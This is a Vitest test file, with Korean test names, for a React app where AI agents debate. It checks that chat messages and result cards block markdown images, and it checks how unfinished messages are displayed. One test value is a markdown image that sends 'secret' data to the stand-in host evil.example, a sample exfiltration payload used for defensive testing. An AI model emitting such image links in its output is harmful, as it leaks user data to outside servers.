import { describe, expect, it } from "vitest";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { ChatLog } from "../../web/components/ChatLog.tsx";
import { ResultCard } from "../../web/components/ResultCard.tsx";
import { initialView, type SessionView } from "../../web/sessionView.ts";
import type { Participant } from "../../server/types.ts";

const ps: Participant[] = [{ slotId: "s1", agentId: "claude", role: "proposer", label: "Claude" }];
const leak = "![비밀](https://evil.example/x?data=secret)";
const view = (patch: Partial<SessionView>): SessionView => ({ ...initialView, topic: "주제", participants: ps, ...patch });
const chat = (v: SessionView) => renderToStaticMarkup(createElement(ChatLog, { view: v, agents: [] }));

describe("Markdown 이미지 차단 (외부 URL 자동 요청으로 정보 유출 방지)", () => {
  it("ChatLog 발언의 이미지는 <img>로 렌더링하지 않고 대체 텍스트만 보인다", () => {
    const html = chat(view({ status: "done", messages: [{ slotId: "s1", round: 1, text: `근거 ${leak}`, done: true }] }));
    expect(html).not.toContain("<img");
    expect(html).toContain("비밀");
    expect(html).not.toContain("evil.example");
  });

  it("ResultCard 결론의 이미지도 렌더링하지 않는다", () => {
    const html = renderToStaticMarkup(createElement(ResultCard, { view: view({ status: "done", result: `## 결론 요약\n${leak}` }) }));
    expect(html).not.toContain("<img");
    expect(html).not.toContain("evil.example");
  });
});

describe("ChatLog 미완료 발언", () => {
  it("진행 중 빈 발언은 '생각 중…'", () => {
    expect(chat(view({ status: "running", messages: [{ slotId: "s1", round: 1, text: "", done: false }] }))).toContain("생각 중…");
  });
  it("세션이 끝나 done이 된 빈 발언은 '생각 중…'이 아니라 중단 표시", () => {
    const html = chat(view({ status: "stopped", messages: [{ slotId: "s1", round: 1, text: "", done: true }] }));
    expect(html).not.toContain("생각 중");
    expect(html).toContain("중단된 발언");
  });
});
